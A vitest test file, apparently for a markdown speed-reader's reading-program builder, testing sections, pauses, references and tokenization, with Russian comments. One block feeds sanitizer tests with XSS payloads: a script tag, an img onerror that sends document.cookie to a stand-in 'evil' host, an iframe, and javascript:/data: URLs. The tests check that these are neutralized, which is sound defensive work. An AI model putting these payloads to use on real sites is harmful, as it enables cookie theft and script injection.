import { describe, it, expect } from 'vitest';
import { readFileSync } from 'node:fs';
import { buildReadingProgram, staticHtml, __test_walkPhrasing } from './buildProgram';
import type { Definition, LinkReference, ImageReference } from 'mdast';

const allWords = (md: string) =>
  buildReadingProgram(md)
    .sections.flatMap((s) => s.blocks.flatMap((b) => (b.kind === 'words' ? b.words.map((w) => w.text) : [])));

describe('buildReadingProgram: секции', () => {
  it('заголовки не читаются, текст до первого заголовка — преамбула', () => {
    const p = buildReadingProgram('intro text\n\n# Title\n\nhello world\n\n## Sub\n\nsecond part\n');
    expect(p.sections.map((s) => s.heading)).toEqual([null, 'Title', 'Sub']);
    expect(allWords('intro text\n\n# Title\n\nhello world')).toEqual(['intro', 'text', 'hello', 'world']);
  });
  it('level секций соответствует #/##', () => {
    const p = buildReadingProgram('# A\n\n## B');
    expect(p.sections.map((s) => s.level)).toEqual([1, 2]);
  });
  it('без заголовков — одна секция-преамбула', () => {
    const p = buildReadingProgram('just text');
    expect(p.sections).toHaveLength(1);
    expect(p.sections[0].heading).toBeNull();
  });
  it('списки и цитаты читаются пословно', () => {
    expect(allWords('- one\n- two\n\n> three four')).toEqual(['one', 'two', 'three', 'four']);
  });
  it('first word абзаца ×1.3, конец абзаца минимум ×2.5', () => {
    const p = buildReadingProgram('раз два три\n\nчетыре пять');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error('expected words');
    expect(w.words[0].pauseAfter).toBeCloseTo(1.3);
    expect(w.words[2].pauseAfter).toBeGreaterThanOrEqual(2.5);
    // второй абзац: первое слово снова ×1.3
    const second = p.sections[0].blocks[1];
    if (second.kind !== 'words') throw new Error('expected words');
    expect(second.words[0].pauseAfter).toBeCloseTo(1.3);
  });
  it('meta: title из первого #, wordCount только из читаемых слов', () => {
    const p = buildReadingProgram('# The Doc\n\na b c');
    expect(p.meta.title).toBe('The Doc');
    expect(p.meta.wordCount).toBe(3); // заголовки в wordCount НЕ входят
  });
  it('пустой документ — пустые sections', () => {
    expect(buildReadingProgram('').sections).toEqual([]);
    expect(buildReadingProgram('\n\n  \n').sections).toEqual([]);
  });
});

describe('static blocks', () => {
  const p = (md: string) => buildReadingProgram(md).sections.flatMap((s) => s.blocks);

  it('GFM-таблица → static-блок с <table>', () => {
    const blocks = p('| a | b |\n|---|---|\n| 1 | 2 |');
    expect(blocks[0].kind).toBe('static');
    expect((blocks[0] as { html: string }).html).toContain('<td>1</td>');
  });
  it('код-фенс → static-блок с <code>', () => {
    const blocks = p('```js\nconst x = 1;\n```');
    expect(blocks[0].kind).toBe('static');
    expect((blocks[0] as { html: string }).html).toContain('<code');
  });
  it('таблица разрывает words-поток: до и после — отдельные blocks', () => {
    const blocks = p('before\n\n| a |\n|---|\n| 1 |\n\nafter');
    expect(blocks.map((b) => b.kind)).toEqual(['words', 'static', 'words']);
  });
  it('staticHtml работает и для одного узла', () => {
    const tree = buildReadingProgram('```py\nx=1\n```');
    expect(tree.sections[0].blocks[0].kind).toBe('static');
  });
  it('raw html-узел не теряется: static-блок с html, содержащим текст (I-1)', () => {
    const blocks = p('<div>note</div>');
    expect(blocks[0].kind).toBe('static');
    expect((blocks[0] as { html: string }).html).toContain('note');
  });
});

/* ── C-1 (final review): static-блок обязан отдавать SANITIZED html ─────────
 * Спека §3, строка 149: «рендерим HTML (rehype → sanitizied HTML-string)».
 * Ветка «trusted local docs» (R6) ОТМЕНЕНА контроллером: чужой клонированный
 * README — основной сценарий, значит html из документа недоверенный.
 * Инвариант: из raw-html-узла в вывод не обязан попасть НИ ОДИН живой тег
 * (разрешена только обёртка fallback <pre>); markdown-разметка (таблица,
 * код-фенс) остаётся разметкой. Мутации-контроль: вернуть allowDangerousHtml
 * -проброс → красные «no live tag»; убрать fallback → красный «no silent loss».
 */
describe('C-1: staticHtml sanitizer (spec §3 «sanitized HTML-string»)', () => {
  const htmlOf = (md: string): string => {
    const blocks = buildReadingProgram(md).sections.flatMap((s) => s.blocks);
    const b = blocks.find((x) => x.kind === 'static');
    if (!b || b.kind !== 'static') throw new Error('нет static-блока');
    return b.html;
  };
  /** Живой тег = «<» + буква. В fallback всё это экранировано в &lt;. */
  const liveTags = (html: string): string[] => html.match(/<\/?[a-zA-Z][^>]*>?/g) ?? [];
  const onlyPre = (html: string): void => {
    expect(liveTags(html).every((t) => /^<\/?pre>$/.test(t)), html).toBe(true);
  };

  it('<script> не доходит до html живым тегом', () => {
    const html = htmlOf('<script>alert(1)</script>');
    expect(html).not.toMatch(/<script/i);
    onlyPre(html);
  });
  it('<img onerror=…> — ни тега, ни живого атрибута-обработчика', () => {
    const html = htmlOf('<img src=x onerror="fetch(\'//evil?d=\'+document.cookie)">');
    expect(html).not.toMatch(/<img/i);
    onlyPre(html);
  });
  it('<iframe src=…> не доходит до html', () => {
    const html = htmlOf('<iframe src="https://evil.dev"></iframe>');
    expect(html).not.toMatch(/<iframe/i);
    onlyPre(html);
  });
  it('style="…javascript:…" не доходит до html атрибутом', () => {
    const html = htmlOf('<p style="background:url(javascript:alert(1))">x</p>');
    onlyPre(html);
    expect(html).not.toMatch(/<p[^>]*style/i);
  });
  it('markdown-таблица остаётся разметкой (sanitize не съедает легитимный html)', () => {
    const html = htmlOf('| a |\n|---|\n| 1 |');
    expect(html).toContain('<table>');
    expect(html).toContain('<td>1</td>');
  });
  it('код-фенс остаётся <pre><code> с классом языка', () => {
    const html = htmlOf('```js\nconst x = 1;\n```');
    expect(html).toContain('<pre><code class="language-js">');
  });
  it('spec §6 «no silent loss»: пустой после sanitize raw-узел отдаёт СВОЁ значение', () => {
    const html = htmlOf('<div>note</div>');
    expect(html).toMatch(/^<pre>/);
    expect(html).toContain('note'); // текст не потерян
    expect(html).not.toContain('<div>'); // …но уже не разметка
  });
  it('fallback экранирует: текст не может стать тегом', () => {
    const html = htmlOf('<script>var a = "<b>";</' + 'script>');
    expect(html).toMatch(/^<pre>/);
    expect(html).not.toContain('<script');
    expect(html).not.toContain('<b>');
    onlyPre(html);
  });
});

describe('C-1b: references — allowlist схем (http/https/mailto)', () => {
  it('javascript:-ссылка: анкор читается, url не регистрируется', () => {
    const p = buildReadingProgram('клики [сюда](javascript:alert(1)) опасно');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error('expected words');
    expect(w.words.map((x) => x.text)).toEqual(['клики', 'сюда', 'опасно']);
    expect(p.references).toEqual([]);
  });
  it('data:-ссылка — то же: анкор остаётся, url не регистрируется', () => {
    const p = buildReadingProgram('[x](data:text/html;base64,PHNjcmlwdD4=)');
    expect(p.references).toEqual([]);
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error('expected words');
    expect(w.words.map((x) => x.text)).toEqual(['x']);
  });
  it('картинка с javascript: src — alt в потоке, url не зарегистрирован', () => {
    const p = buildReadingProgram('![злой](javascript:alert(1))');
    expect(p.references).toEqual([]);
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error('expected words');
    expect(w.words.map((x) => x.text)).toEqual(['злой']);
  });
  it('mailto: разрешена и регистрируется', () => {
    const p = buildReadingProgram('[почта](mailto:a@b.dev)');
    expect(p.references).toEqual([{ url: 'mailto:a@b.dev', title: 'почта', kind: 'link', sectionIdx: 0 }]);
  });
  it('относительный url (без схемы) разрешён — регрессии нет', () => {
    const p = buildReadingProgram('[a](docs/x.md)');
    expect(p.references.map((r) => r.url)).toEqual(['docs/x.md']);
  });
  it('https:// и http:// разрешены', () => {
    const p = buildReadingProgram('[a](https://ok.dev) [b](http://ok2.dev)');
    expect(p.references.map((r) => r.url)).toEqual(['https://ok.dev', 'http://ok2.dev']);
  });
  it('в references не попадают ни javascript:, ни data: url (экран «Источники» упразднён)', () => {
    const p = buildReadingProgram('текст [x](javascript:alert(1)) [y](https://ok.dev)');
    expect(p.references.map((r) => r.url)).toEqual(['https://ok.dev']);
    expect(JSON.stringify(p.references)).not.toMatch(/javascript:/i);
  });
});

describe('boundary modes', () => {
  const md = 'pre\n\n# H1\n\ntext\n\n## H2\n\ntext2\n\n### H3\n\ntext3';
  // секции: [null(преамбула), H1, H2, H3]
  const breaks = (boundary: 'h1' | 'h1h2' | 'all' | 'off') =>
    buildReadingProgram(md, { boundary }).sections.map((s) => s.break);
  it('h1 — только #', () => expect(breaks('h1')).toEqual([false, true, false, false]));
  it('h1h2 — # и ##', () => expect(breaks('h1h2')).toEqual([false, true, true, false]));
  it('all — любой заголовок', () => expect(breaks('all')).toEqual([false, true, true, true]));
  it('off — нигде', () => expect(breaks('off')).toEqual([false, false, false, false]));
  it('дефолт — all', () =>
    expect(buildReadingProgram(md).sections.map((s) => s.break)).toEqual([false, true, true, true]));
});

// План 3.5 T2 (решение №6): меток [n] в потоке НЕТ, ссылки живут только в
// program.references (+sectionIdx для группировки в UI), экран «Источники»
// упразднён — секция не генерируется.
describe('references — без меток (plan 3.5 T2)', () => {
  it('анкор читается как слово, меток нет, URL в references с sectionIdx', () => {
    const p = buildReadingProgram('Смотри [Sample](https://example.org) тут');
    const words = p.sections[0].blocks[0];
    if (words.kind !== 'words') throw new Error();
    expect(words.words.map((w) => w.text)).toEqual(['Смотри', 'Sample', 'тут']);
    expect(p.references).toEqual([
      { url: 'https://example.org', title: 'Sample', kind: 'link', sectionIdx: 0 },
    ]);
  });
  it('дедупликация: один URL — одна reference, сквозная нумерация = индекс в массиве', () => {
    const p = buildReadingProgram('[a](u1) и [b](u1) и [c](u2)');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error();
    expect(w.words.map((x) => x.text)).toEqual(['a', 'и', 'b', 'и', 'c']);
    expect(p.references.map((r) => r.url)).toEqual(['u1', 'u2']);
    expect(p.references.map((r) => r.sectionIdx)).toEqual([0, 0]);
  });
  it('sectionIdx — секция первого появления (дедуп сохраняет первую)', () => {
    const p = buildReadingProgram('pre [a](u1)\n\n# S1\n\nx [b](u2) [a](u1)\n');
    expect(p.references).toEqual([
      { url: 'u1', title: 'a', kind: 'link', sectionIdx: 0 },
      { url: 'u2', title: 'b', kind: 'link', sectionIdx: 1 },
    ]);
  });
  it('дедуп + kind: повторная встреча того же url НЕ объединяет kind — первый выигрывает', () => {
    // один url как картинка и как ссылка — редкий случай; решение одно:
    // первая регистрация задаёт kind/title/sectionIdx, повторные — no-op.
    const p = buildReadingProgram('![diagram](https://x.dev/i.png) и [link](https://x.dev/i.png)');
    expect(p.references).toEqual([
      { url: 'https://x.dev/i.png', title: 'diagram', kind: 'image', sectionIdx: 0 },
    ]);
  });
  it('sectionIdx без преамбулы: нумерация по финальному массиву секций', () => {
    const p = buildReadingProgram('# S1\n\nx [a](u1)\n\n## S2\n\ny [b](u2)\n');
    expect(p.sections.map((s) => s.heading)).toEqual(['S1', 'S2']);
    expect(p.references.map((r) => r.sectionIdx)).toEqual([0, 1]);
  });
  it('голосой autolink: URL НЕ попадает в поток, только в references', () => {
    const p = buildReadingProgram('see https://auto.ru ok');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error();
    expect(w.words.map((x) => x.text)).toEqual(['see', 'ok']);
    expect(p.references.map((r) => r.url)).toEqual(['https://auto.ru']);
  });
  it('картинка: alt в потоке, src в references, без метки', () => {
    const p = buildReadingProgram('![diagram](img.png)');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error();
    expect(w.words.map((x) => x.text)).toEqual(['diagram']);
    expect(p.references[0]).toEqual({ url: 'img.png', title: 'diagram', kind: 'image', sectionIdx: 0 });
  });
  it('пустой alt/anchor — в потоке ничего, reference регистрируется', () => {
    const p = buildReadingProgram('а ![](e.png) б');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error();
    expect(w.words.map((x) => x.text)).toEqual(['а', 'б']);
    expect(p.references.map((r) => r.url)).toEqual(['e.png']);
  });
  it('«Источники» упразднён: секция не генерируется, ссылки — только в references', () => {
    const p = buildReadingProgram('text [a](https://x.dev)');
    expect(p.sections.some((s) => s.heading === 'Источники')).toBe(false);
    expect(p.references.map((r) => r.url)).toEqual(['https://x.dev']);
  });
  it('без ссылок — references пустой', () => {
    const p = buildReadingProgram('plain text');
    expect(p.references).toEqual([]);
  });
  it('ссылка внутри списка/цитаты читается (тот же обход)', () => {
    const p = buildReadingProgram('- смотри [doc](d.md)\n\n> см. [link](l.md)');
    const words = (i: number) => {
      const b = p.sections[0].blocks[i];
      if (b.kind !== 'words') throw new Error('expected words');
      return b.words;
    };
    expect(words(0).map((w) => w.text)).toEqual(['смотри', 'doc']);
    expect(words(1).map((w) => w.text)).toEqual(['см.', 'link']);
    expect(p.references.map((r) => r.url)).toEqual(['d.md', 'l.md']);
  });
});

describe('references: review round 1 (I-1, I-2)', () => {
  it('ссылка, оборачивающая картинку: одна reference kind link, src не регистрируется', () => {
    const p = buildReadingProgram('[![diagram](d.png)](https://x.dev/y)');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error();
    expect(w.words.map((x) => x.text)).toEqual(['diagram']);
    expect(p.references).toEqual([{ url: 'https://x.dev/y', title: 'diagram', kind: 'link', sectionIdx: 0 }]);
  });
  it('код-блок внутри пункта списка — свой static-блок, не теряется и не читается словами', () => {
    const md = '- before\n\n  ```js\n  const zebra = 1;\n  ```\n\n- after\n';
    const blocks = buildReadingProgram(md).sections[0].blocks;
    expect(blocks.map((b) => b.kind)).toEqual(['words', 'static', 'words']);
    const st = blocks[1];
    if (st.kind !== 'static') throw new Error();
    expect(st.html).toContain('zebra');
    expect(allWords(md)).toEqual(['before', 'after']);
  });
  it('GFM-таблица внутри списка — static-блок, не читается пословно', () => {
    const md = '- intro\n\n  | a | b |\n  |---|---|\n  | 1 | 2 |\n\n- outro\n';
    const blocks = buildReadingProgram(md).sections[0].blocks;
    expect(blocks.map((b) => b.kind)).toEqual(['words', 'static', 'words']);
    const st = blocks[1];
    if (st.kind !== 'static') throw new Error();
    expect(st.html).toContain('<td>1</td>');
    expect(allWords(md)).toEqual(['intro', 'outro']);
  });
});

// ============ FINAL-WAVE (final review, Opus 5.5): B1, B2, ruling-(b), N2 ============

const wordsOf = (md: string, block = 0, section = 0) => {
  const b = buildReadingProgram(md).sections[section].blocks[block];
  if (!b || b.kind !== 'words') throw new Error(`expected words block at ${section}/${block}`);
  return b.words;
};

describe('FINAL-WAVE B1: ссылки в reference-стиле (spec §3, §6 — молчаливая потеря)', () => {
  it('[Sample][ref] + definition → анкор читается (без метки), URL из definition', () => {
    const p = buildReadingProgram('Смотри [Sample][ref] тут\n\n[ref]: https://example.org "t"\n');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error('expected words');
    expect(w.words.map((x) => x.text)).toEqual(['Смотри', 'Sample', 'тут']);
    expect(p.references).toEqual([{ url: 'https://example.org', title: 't', kind: 'link', sectionIdx: 0 }]);
  });
  it('definition не попадает в слова и не создаёт блоков', () => {
    const md = '[a][r]\n\n[r]: https://r.dev\n';
    expect(allWords(md)).toEqual(['a']);
    const blocks = buildReadingProgram(md).sections[0].blocks;
    expect(blocks).toHaveLength(1);
  });
  it('нет определения — текст НЕ теряется: литерал остаётся, метки и reference нет', () => {
    // CommonMark/remark: при отсутствии определения ссылка не парсится как linkReference
    // → отдаёт литералом; ни одна ветка не должна её молча выбросить (spec §6)
    const p = buildReadingProgram('читай [Sample][missing] здесь');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error('expected words');
    expect(w.words.map((x) => x.text).join(' ')).toContain('Sample');
    expect(p.references).toEqual([]);
  });
  it('shortcut-ссылка [ref] резолвится по definition: анкор читается (без метки)', () => {
    const p = buildReadingProgram('см. [ref]!\n\n[ref]: https://short.dev "S"\n');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error('expected words');
    // «!» — чисто-символьный токен, склеен с предыдущим словом (решение №4)
    expect(w.words.map((x) => x.text)).toEqual(['см.', 'ref!']);
    expect(p.references).toEqual([{ url: 'https://short.dev', title: 'S', kind: 'link', sectionIdx: 0 }]);
  });
  it('imageReference: alt в потоке, src из definition в references (kind image)', () => {
    const p = buildReadingProgram('![diagram][img]\n\n[img]: https://cdn/img.png "Cap"\n');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error('expected words');
    expect(w.words.map((x) => x.text)).toEqual(['diagram']);
    expect(p.references).toEqual([{ url: 'https://cdn/img.png', title: 'Cap', kind: 'image', sectionIdx: 0 }]);
  });
  it('imageReference без определения — ничего не теряется (литерал)', () => {
    const p = buildReadingProgram('![][gone] text');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error('expected words');
    expect(w.words.map((x) => x.text).join(' ')).toContain('![][gone]');
    expect(p.references).toEqual([]);
  });
  it('reference-ссылка внутри списка и цитаты читается', () => {
    const p = buildReadingProgram('- пункт [doc][d]\n\n> см. [doc][d]\n\n[d]: https://d.dev\n');
    const blocks = p.sections[0].blocks;
    const w = blocks[0];
    if (w.kind !== 'words') throw new Error('expected words');
    expect(w.words.map((x) => x.text)).toEqual(['пункт', 'doc']);
    const b2 = blocks[1];
    if (b2.kind !== 'words') throw new Error('expected words');
    expect(b2.words.map((x) => x.text)).toEqual(['см.', 'doc']);
    expect(p.references.map((r) => r.url)).toEqual(['https://d.dev']);
  });
  it('[defensive] linkReference БЕЗ определения → текст анкора (синтетическое дерево)', () => {
    const ref: LinkReference = {
      type: 'linkReference', identifier: 'gone', label: 'gone', referenceType: 'full',
      children: [{ type: 'text', value: 'Sample' }],
    };
    const { words, refs } = __test_walkPhrasing([ref]);
    expect(words.map((x) => x.text)).toEqual(['Sample']);
    expect(refs).toEqual([]);
  });
  it('[defensive] imageReference БЕЗ определения → alt; С определением → url в references', () => {
    const img: ImageReference = { type: 'imageReference', identifier: 'gone', label: 'gone', referenceType: 'full', alt: 'Diagram' };
    const miss = __test_walkPhrasing([img]);
    expect(miss.words.map((x) => x.text)).toEqual(['Diagram']);
    expect(miss.refs).toEqual([]);

    const defs = new Map<string, Definition>([
      ['d', { type: 'definition', identifier: 'd', label: 'd', url: 'https://cdn/i.png', title: null }],
    ]);
    const hit = __test_walkPhrasing([{ ...img, identifier: 'd', label: 'd' }], defs);
    expect(hit.words.map((x) => x.text)).toEqual(['Diagram']);
    expect(hit.refs).toEqual([{ url: 'https://cdn/i.png', title: 'Diagram', kind: 'image', sectionIdx: 0 }]);
  });
});

describe('FINAL-WAVE B2: blockquote разбирается на уровне блоков (ruling T7 round-2 (a))', () => {
  it('цитата внутри пункта списка: "- > text" читается', () => {
    expect(allWords('- > text')).toEqual(['text']);
  });
  it('список внутри цитаты: "> - item [x](y)" читается, ссылка получает метку', () => {
    const p = buildReadingProgram('> - item [x](y)\n> - two\n');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error('expected words');
    expect(w.words.map((x) => x.text)).toEqual(['item', 'x', 'two']);
    expect(p.references.map((r) => r.url)).toEqual(['y']);
  });
  it('код внутри цитаты → static-блок, не теряется', () => {
    const blocks = buildReadingProgram('> ```js\n> const zebra = 1;\n> ```\n').sections[0].blocks;
    expect(blocks.map((b) => b.kind)).toEqual(['static']);
    const st = blocks[0];
    if (st.kind !== 'static') throw new Error('expected static');
    expect(st.html).toContain('zebra');
  });
  it('GFM-таблица внутри цитаты → static-блок', () => {
    const blocks = buildReadingProgram('> | a | b |\n> |---|---|\n> | 1 | 2 |\n').sections[0].blocks;
    expect(blocks.map((b) => b.kind)).toEqual(['static']);
    const st = blocks[0];
    if (st.kind !== 'static') throw new Error('expected static');
    expect(st.html).toContain('<td>1</td>');
  });
  it('код в цитате разрывает words-поток: words | static | words', () => {
    const p = buildReadingProgram('> до\n>\n> ```js\n> const zebra = 1;\n> ```\n>\n> после\n');
    const blocks = p.sections[0].blocks;
    expect(blocks.map((b) => b.kind)).toEqual(['words', 'static', 'words']);
    expect(allWords('> до\n>\n> ```js\n> const zebra = 1;\n> ```\n>\n> после\n')).toEqual(['до', 'после']);
  });
  it('заголовок внутри цитаты не читается (как везде)', () => {
    expect(allWords('> # H secret\n>\n> body text')).toEqual(['body', 'text']);
  });
  it('вложенная цитата в цитате + список в ней — без потерь', () => {
    expect(allWords('> outer\n>\n> > inner\n>\n> > - deep\n')).toEqual(['outer', 'inner', 'deep']);
  });
  it('cписок с цитатой внутри пункта: code внутри цитаты → static, слова не теряются', () => {
    const md = '- intro\n\n  > quoted\n  >\n  > ```js\n  > const zebra = 1;\n  > ```\n\n- outro\n';
    const blocks = buildReadingProgram(md).sections[0].blocks;
    expect(blocks.map((b) => b.kind)).toEqual(['words', 'static', 'words']);
    expect(allWords(md)).toEqual(['intro', 'quoted', 'outro']);
  });
});

describe('FINAL-WAVE ruling-(b): title ссылки-картинки', () => {
  it('link>image: title = alt', () => {
    const p = buildReadingProgram('[![alt2](d.png)](https://x.dev/y)');
    expect(p.references).toEqual([{ url: 'https://x.dev/y', title: 'alt2', kind: 'link', sectionIdx: 0 }]);
  });
  it('link>image с пустым alt → title = url (не пустая строка), в потоке ничего', () => {
    const p = buildReadingProgram('[![](e.png)](https://x.dev/y)');
    expect(allWords('[![](e.png)](https://x.dev/y)')).toEqual([]);
    expect(p.references).toEqual([
      { url: 'https://x.dev/y', title: 'https://x.dev/y', kind: 'link', sectionIdx: 0 },
    ]);
  });
});

// План 3.5 T2: экран «Источники» упразднён — финальной секции нет ни в одном
// boundary-режиме (ссылки — только program.references, UI-таб «Ссылки»).
describe('план 3.5: «Источники» упразднён во всех boundary-режимах', () => {
  for (const boundary of ['h1', 'h1h2', 'all', 'off'] as const) {
    it(`boundary=${boundary} — секции «Источники» нет`, () => {
      const p = buildReadingProgram('text [a](https://x.dev)', { boundary });
      expect(p.sections.some((s) => s.heading === 'Источники')).toBe(false);
      expect(p.references).toHaveLength(1);
    });
  }
});

describe('FINAL-WAVE: ветки walkPhrasing (пустой анкор, inline-форматирование, inline-html)', () => {
  it('reference-ссылка без title в определении → title = текст анкора', () => {
    const p = buildReadingProgram('[Sample][ref]\n\n[ref]: https://example.org\n');
    expect(p.references).toEqual([{ url: 'https://example.org', title: 'Sample', kind: 'link', sectionIdx: 0 }]);
  });
  it('ссылка с пустым анкором → в потоке ничего, reference регистрируется (title = url)', () => {
    const p = buildReadingProgram('x [](https://e.dev) y');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error('expected words');
    expect(w.words.map((x) => x.text)).toEqual(['x', 'y']);
    expect(p.references).toEqual([{ url: 'https://e.dev', title: 'https://e.dev', kind: 'link', sectionIdx: 0 }]);
  });
  it('strong|emphasis|delete|inlineCode читаются пословно', () => {
    expect(allWords('а **жир** *кур* ~~зач~~ `код` б')).toEqual(['а', 'жир', 'кур', 'зач', 'код', 'б']);
  });
  it('inline-html теги не читаются словами, их текст — читается', () => {
    expect(allWords('текст <b>bold</b> тут')).toEqual(['текст', 'bold', 'тут']);
  });
  it('ссылка внутри strong: анкор читается', () => {
    const p = buildReadingProgram('см. **[Sample](https://example.org)** тут');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error('expected words');
    expect(w.words.map((x) => x.text)).toEqual(['см.', 'Sample', 'тут']);
    expect(p.references.map((r) => r.url)).toEqual(['https://example.org']);
  });
});

describe('FINAL-WAVE: reference-ссылки — детали', () => {
  it('identifier регистронезависим: [A][REF] находит [ref]: url', () => {
    const p = buildReadingProgram('[Текст][REF]\n\n[ref]: https://case.dev\n');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error('expected words');
    expect(w.words.map((x) => x.text)).toEqual(['Текст']);
    expect(p.references[0].url).toBe('https://case.dev');
  });
  it('collision: inline-ссылка и reference на один URL → одна reference', () => {
    const p = buildReadingProgram('[a](https://same.dev) [b][r]\n\n[r]: https://same.dev\n');
    const w = p.sections[0].blocks[0];
    if (w.kind !== 'words') throw new Error('expected words');
    expect(w.words.map((x) => x.text)).toEqual(['a', 'b']);
    expect(p.references).toHaveLength(1);
  });
});

describe('FINAL-WAVE: ветки walkPhrasing #2', () => {
  it('hard-break (два пробела) читается как пробел-разделитель', () => {
    expect(allWords('строка1  \nстрока2')).toEqual(['строка1', 'строка2']);
  });
  it('[defensive] alt === null у картинки/ссылки-обёртки → не падает, берёт url', () => {
    const { words, refs } = __test_walkPhrasing([
      { type: 'imageReference', identifier: 'x', label: 'x', referenceType: 'shortcut' },
    ]);
    expect(words).toEqual([]);
    expect(refs).toEqual([]);
  });
});

// Находка ревью плана 3.5 №1 (BLOCKER): абзац из одних символьных токенов («—»,
// «… … …», «→») — flushSink пушил ПУСТОЙ words-блок (mergeSymbolWords → []), и
// обход вешал множители на b.words[0] → TypeError: рендер-краш Reader, CLI sr падал.
describe('абзац из одних символов — пустой words-блок не эмитится', () => {
  it('«—» документ: не падает, секция отсеивается', () => {
    expect(() => buildReadingProgram('—\n')).not.toThrow();
    expect(buildReadingProgram('—\n').sections).toEqual([]);
  });
  it('«… … …» абзац: не падает, слов нет', () => {
    expect(() => buildReadingProgram('… … …\n')).not.toThrow();
    expect(allWords('… … …\n')).toEqual([]);
  });
  it('«→» перед текстом: не падает, текст читается, пустых words-блоков нет', () => {
    const p = buildReadingProgram('→\n\nтекст\n');
    expect(allWords('→\n\nтекст\n')).toEqual(['текст']);
    for (const b of p.sections.flatMap((s) => s.blocks)) {
      if (b.kind === 'words') expect(b.words.length, 'пустой words-блок').toBeGreaterThan(0);
    }
  });
});

// Находка приёмки: токенизатор не резал слова на косой черте — «буквам/цифрам,»
// был одним кадром. Правила реза закреплены в tokenize.test.ts; здесь —
// сквозное поведение внутри программы чтения.
describe('buildReadingProgram: резка letter/letter по косой черте', () => {
  const wordsOf = (md: string) => {
    const p = buildReadingProgram(md);
    const b = p.sections[0].blocks[0];
    if (b.kind !== 'words') throw new Error('expected words');
    return b.words;
  };
  it('«буквам/цифрам,» → 2 слова с правильными паузами', () => {
    const w = wordsOf('буквам/цифрам, конец');
    expect(w.map((x) => x.text)).toEqual(['буквам', 'цифрам,', 'конец']);
    expect(w[0].pauseAfter).toBeCloseTo(1.3);   // first-of-para ×1.3 — ТОЛЬКО у первой части
    expect(w[1].pauseAfter).toBeCloseTo(1.5);   // хвост ',' → ×1.5, без ×1.3
    expect(w[2].pauseAfter).toBeGreaterThanOrEqual(2.5); // конец абзаца
  });
  it('first-of-para ×1.3 не двойится на второй части', () => {
    const w = wordsOf('a/b');
    expect(w.map((x) => x.text)).toEqual(['a', 'b']);
    expect(w[0].pauseAfter).toBeCloseTo(1.3);
    expect(w[1].pauseAfter).toBeCloseTo(2.5); // конец абзаца, НЕ 1.3·1.3
  });
  it('технические токены: «floor((L−1)/2)», «node:http» не тронуты; безбуквенная дата склеена по инварианту', () => {
    const w = wordsOf('см. floor((L−1)/2) и (2026-11-11). узел node:http');
    expect(w.map((x) => x.text)).toEqual(
      ['см.', 'floor((L−1)/2)', 'и (2026-11-11).', 'узел', 'node:http']);
  });
  it('«a/b/c» → 3 кадра, «в/в» → 2 кадра', () => {
    expect(wordsOf('a/b/c').map((x) => x.text)).toEqual(['a', 'b', 'c']);
    expect(wordsOf('в/в режим').map((x) => x.text)).toEqual(['в', 'в', 'режим']);
  });
  it('wordCount считает части раздельно', () => {
    expect(buildReadingProgram('буквам/цифрам').meta.wordCount).toBe(2);
  });
});

// Решение владельца (приёмка 3.5, принято 2026-11-11): дефис между буквами —
// граница слова, «рельсы-направляющие» — два кадра (правила в tokenize.test.ts).
describe('buildReadingProgram: резка letter-letter по дефису (приёмка 3.5)', () => {
  const wordsOf = (md: string) => {
    const p = buildReadingProgram(md);
    const b = p.sections[0].blocks[0];
    if (b.kind !== 'words') throw new Error('expected words');
    return b.words;
  };
  it('абзац «Проверь: рельсы-направляющие по бокам» → последовательность слов', () => {
    const w = wordsOf('Проверь: рельсы-направляющие по бокам');
    expect(w.map((x) => x.text)).toEqual(
      ['Проверь:', 'рельсы-', 'направляющие', 'по', 'бокам']);
    expect(w[0].pauseAfter).toBeCloseTo(1.5 * 1.3); // ':' ×1.5, first-of-para ×1.3 — только на первой
    expect(w[1].pauseAfter).toBe(1);                // хвостовой дефис — без паузы, ×1.3 не дублируется
    expect(w[2].pauseAfter).toBeCloseTo(1.4);       // 12 букв → length-ярус
    expect(w[3].pauseAfter).toBe(1);
    expect(w[4].pauseAfter).toBeGreaterThanOrEqual(2.5); // конец абзаца
  });
  it('wordCount считает дефисные части раздельно', () => {
    expect(buildReadingProgram('рельсы-направляющие').meta.wordCount).toBe(2);
  });
});

// Решение владельца (приёмка 3.5, 2026-11-11): паттерн-склейка §-ссылок и
// инвариант «кадр обязан содержать букву \p{L}» — сквозное поведение внутри
// программы чтения (правила закреплены юнитами в tokenize.test.ts).
describe('buildReadingProgram: паттерн-склейка ссылок (приёмка 3.5)', () => {
  const wordsOf = (md: string) => {
    const p = buildReadingProgram(md);
    const b = p.sections[0].blocks[0];
    if (b.kind !== 'words') throw new Error('expected words');
    return b.words;
  };
  it('«... решениям | спеки | §11 | (2026-11-11).» → склейка; инвариант уводит безбуквенный кадр к «спеки»', () => {
    const w = wordsOf('соответствует приёмочным решениям спеки §11 (2026-11-11).');
    expect(w.map((x) => x.text)).toEqual([
      'соответствует', 'приёмочным', 'решениям', 'спеки §11 (2026-11-11).',
    ]);
    expect(w[3].pauseAfter).toBeGreaterThanOrEqual(2.5); // конец абзаца + «).»
  });
  it('«считается— | §11 | п. | 1)» → «считается—», «§11 п. 1)»', () => {
    expect(allWords('пунктуация не считается — §11 п. 1) и заперта')).toEqual([
      'пунктуация', 'не', 'считается—', '§11 п. 1)', 'и', 'заперта',
    ]);
  });
  it('одиночный «(1)» в начале блока → приклеен к следующему, first-of-para ×1.3 на склеенном кадре', () => {
    const w = wordsOf('(1) первый кадр');
